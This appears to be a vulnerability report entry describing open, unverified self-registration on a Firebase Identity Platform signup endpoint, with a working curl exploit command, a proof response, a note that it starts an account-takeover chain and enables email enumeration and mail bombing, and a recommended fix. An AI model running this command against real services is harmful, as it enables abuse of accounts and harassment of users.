# F1 - Open Firebase Self-Registration

**Severity:** HIGH
**Status (Dec 2026):** EXISTS
**Still the root of all other vulnerabilities**

## What it is

Firebase Identity Platform's `accounts:signUp` endpoint accepts any email/password combo with no:
- Captcha / reCAPTCHA
- Rate limiting
- Email verification required
- App Check

## How to exploit

```bash
# API key from the login page (public, by design)
API_KEY="AIza<redacted>"

# Create a Firebase account for any email
curl -s "https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=$API_KEY" \
  -H "Content-Type: application/json" \
  -d '{"email":"anyone@example.com","password":"TestPass123!","returnSecureToken":true}'
```

Response includes an ID token with `"email_verified": false`.

## Why it matters

This is step 1 of the account takeover chain (F1 → F2 → F2b). Even though F2 is now patched,
open signup is still useful for:
- Email enumeration (F7)
- Mail bombing (via OTP endpoint)
- Targeting if/when F2 is bypassed again

## Proof

```json
{
  "idToken": "eyJhbGci...",
  "email": "f1f2-roundtrip-29083@example.invalid",
  "email_verified": false,
  "localId": "YlFxUkKqcLOow0lyK1bUjlky6XC3"
}
```

## Fix

Add captcha/reCAPTCHA to `accounts:signUp`, implement rate limiting, require email verification
before token is usable at the backend.
